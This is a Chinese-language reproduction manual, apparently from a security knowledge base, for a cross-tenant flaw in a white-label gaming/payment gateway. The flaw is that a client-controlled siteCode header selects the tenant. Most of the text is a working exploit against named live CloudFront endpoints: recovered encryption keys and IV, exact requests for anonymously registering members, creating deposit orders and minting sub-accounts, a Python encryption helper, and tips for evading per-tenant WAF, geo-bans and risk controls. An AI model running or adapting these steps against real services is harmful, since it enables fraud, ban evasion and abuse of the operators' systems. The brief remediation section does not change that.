# WG-lobby 白标网关「换门面」：siteCode 头即租户选择 + 跨租户铸造会员/订单（复现手册）

## 0. 结论
- `/hall/api` 网关按**客户端可控的 `siteCode` 请求头**选择租户后端/租户配置，不校验请求是否来自该租户自己的前端门面域名。
- 因此可任选一个已接入集群的租户门面（本例 1387 的 CloudFront）作为通用入口，带 `siteCode:1863` 完成 1863 租户的：注册会员 → 建存款单 → 铸下级账号 → transferConfirm。
- 数据真实落库：同一会话在 1863 **自有网关**能读回同一订单。
- 边界：会话按租户绑定，同一会话换 siteCode 恒 `410099`（当前设备已登出）。所以不是「跨租户读他人数据」，而是「任意租户门面都能用来操作自己在该租户的账号/订单」；真正暴露的是 per-tenant 前端控制层（CloudFront / WAF / 地域封禁 / 限速 / 前端风控信封）失效。
- 同一根因的另一面（匿名跨租户写 OSS）见 kb 626；本条聚焦账号/订单面与门面绕过。

## 1. 观察到的资产
- 门面 A：`https://d1unp15hrp7ngf.cloudfront.net`（前端 siteCode=1387，currency=CNY）
- 门面 B：`https://d23b589l4be0kc.cloudfront.net`（前端 siteCode=1863，currency=USDT）
- 两者均可直连；同一集群共享后端租户路由。

## 2. 前置与信封
- 无需账号：`GET /hall/api/gohal/getSysInfo?os_type=2`（头 `siteCode` + `currency`）→ `data.token` 为公开 staticToken。
- 平台信封 k1：`md5(staticToken + md5hex(staticToken))[2:18]`；本集群实测 `9280d8e388259b22`。
- IV：`5421698523412578`；AES-128-CBC + zeroPad + base64；头 `x-data-mode: chipher`、`Content-Type: text/plain`。
- 会话信封 k2：`md5(session_key + uid)[:16]`；头 `token: <session_key>`、`x-object-id: {"uid":"<uid>"}`。
- 注册/登录接口路径需带尾部 LF：`/hall/api/member/register%0a`。

## 3. 复现步骤（判据逐条）

### 3.1 任一门面按 siteCode 头解析租户配置
```
GET https://d1unp15hrp7ngf.cloudfront.net/hall/api/gohal/getSysInfo?os_type=2
siteCode: 1863
currency: USDT
→ 200 {"code":1,"data":{"token":"<REDACTED staticToken>",...}}
```
1387 网关对 1863 头返回同集群公开 staticToken —— 说明租户由请求头决定。

### 3.2 在 1387 门面上注册 1863 会员（匿名）
```
POST https://d1unp15hrp7ngf.cloudfront.net/hall/api/member/register%0a
siteCode: 1863
currency: USDT
token: <REDACTED staticToken>
x-data-mode: chipher
Content-Type: text/plain

Body: base64(AES-128-CBC(k1, IV, zeroPad)){
  "loginId":"zz37vdkwvhg","username":"zz37vdkwvhg","account":"zz37vdkwvhg",
  "platformId":"zz37vdkwvhg","passwd":"<REDACTED>","pkgId":1,"accountType":2,
  "currency":"USDT","inviteCode":"","clientType":5,"os_type":4,
  "registerType":1,"inviterId":1,"realName":"TESTUSER"
}
→ 200 {"code":1,"msg":"返回成功","data":{"userId":966671012,
     "userInfos":{"session_key":"<REDACTED session_key>",...}}}
```
判据：`code=1` + 真实 `userId` + 可用 `session_key`（另两次测得 userId=273171199 / 766400506）。

### 3.3 在 1387 门面上为 1863 建存款单
```
POST https://d1unp15hrp7ngf.cloudfront.net/hall/api/finance/pay/offlineOrderV3
siteCode: 1863
currency: USDT
token: <REDACTED session_key>
x-object-id: {"uid":"966671012"}
x-data-mode: chipher

Body: AES-128-CBC(k2){
  "paymentid":2004,"receive_id":90044,"money":"100","payCurrency":"USDT",
  "mergeStatus":0,"pnt":"NORMAL","memberReduceMode":0,"activeConfig":{},"name":""
}
→ 200 {"code":1,"data":{"order_no":"200186325080000383316","payment_id":9,
     "payment_name":"银行卡","amount":"100","status":1,"status_name":"等待支付"}}
```
判据：`order_no` 前缀即租户号（`2001863…`），`status_name=等待支付`。

### 3.4 交叉复核：订单真实落在 1863 自有网关
```
POST https://d23b589l4be0kc.cloudfront.net/hall/api/finance/pay/orderInfo
siteCode: 1863
currency: USDT
token: <同一 session_key>
x-object-id: {"uid":"966671012"}

Body: AES(k2){"order_no":"200186325080000383316"}
→ 200 {"code":1,"data":{"order_no":"200186325080000383316","order_type_name":"存款",
     "amount":"100","status":1,"status_name":"等待支付"}}
```
这一步是「不是本地伪影」的关键判据。同网关 `transferConfirm` 亦返回 `code=1`（订单置为确认中）。

### 3.5 在 1387 门面上为 1863 铸下级账号
```
POST https://d1unp15hrp7ngf.cloudfront.net/hall/api/agent/promote/batchCreateAccount
siteCode: 1863
currency: USDT
token: <session_key>
x-object-id: {"uid":"966671012"}

Body: AES(k2){"accountType":2,"list":[{"username":"zz37cisaxst","password":"<REDACTED>"}]}
→ 200 {"code":1,"data":{"succeedList":[{"username":"zz37cisaxst","password":"<REDACTED>"}],
     "failedList":null}}
```
子号在 1863 登录 `code=1`，且 `parentId=966671012`。

### 3.6 边界对照：会话按租户绑定
```
POST https://d1unp15hrp7ngf.cloudfront.net/hall/api/member/user/info
siteCode: 1387
currency: CNY
token: <1863 的 session_key>
x-object-id: {"uid":"966671012"}
→ 200 {"code":-1,"err_code":410099,
     "msg":"The current device has been logged out, please log in again"}
```
1387 / 1185 / 2122 头同样 410099。本漏洞不主张跨租户读他人数据。

## 4. 最小信封工具（Python，按本条参数）
```python
import hashlib, base64
from Crypto.Cipher import AES

IV = b'5421698523412578'
STATIC = '9280d8e388259b22'  # md5(staticToken+md5hex(staticToken))[2:18]

def enc(data: bytes, key: bytes) -> str:
    pad = (16 - len(data) % 16) % 16          # zeroPad，注意不是 PKCS7
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(data + b'\x00'*pad)).decode()

k1 = STATIC.encode()
k2 = hashlib.md5((session_key + str(uid)).encode()).hexdigest()[:16].encode()
```

## 5. 判据表
| 现象 | 含义 |
|---|---|
| 任一落地域 + 任意已接入 siteCode → code=1 + 同一 staticToken | 租户由请求头选择，门面无绑定 |
| register%0a 回 code=1 + userId + session_key | 匿名铸造真实会员成功 |
| offlineOrderV3 回 order_no 前缀=租户号 | 订单写入目标租户 |
| 同一会话在目标租户自有网关读回同单 | 数据真实落库（关键判据） |
| 同会话换 siteCode → 410099 | 会话按租户绑定（本条边界，不代表漏洞不成立） |
| getSysInfo 回 41000 | 该租户未接入本网关集群，换门面/换租户 |

## 6. 失败常见原因
1. 走了系统代理 → 200 但正文是代理页：`trust_env=False` / `--noproxy '*'`。
2. `currency` 不是该租户启用币种（1387=CNY，1863=USDT）→ 41000 / 410099。
3. 缺 `x-data-mode: chipher`、body 未加密、或注册路径没带 `%0a` → 参数错误/410099。
4. staticToken 与会话 session_key 混用（无会话接口用前者，登录后接口用后者）。
5. 目标租户本身有 9110「Access Restricted」风控时，换门面不会解除服务端风控，要挑无风控租户门面。
6. 把 410099 当成「接口不存在」：它同时是设备态门禁与会话租户不匹配的统一错误码。

## 7. 影响与修复
- 影响：per-tenant 的 CloudFront 分发、WAF 规则、地域封禁、入口限速、前端风控信封均被「换一个租户门面」绕过；匿名者可在被封禁租户上持续注册/建单/铸号。
- 与 kb 626（siteCode 客户端可控 → 匿名跨租户写 OSS）同根因，可组合利用。
- 修复：siteCode 必须源自服务端会话/来源站点/签名，并与请求所属租户强绑定校验，禁止作为纯客户端路由参数。

## 8. 产物
2026-11-12 任务工作目录：`xtenant.py` / `xtenant2.py` / `confusion.py` / `xref.py`，结果 `xtenant2.json` / `confusion.json` / `xref.json`（python3.10 + requests + pycryptodome，直连 CloudFront，`trust_env=False`）。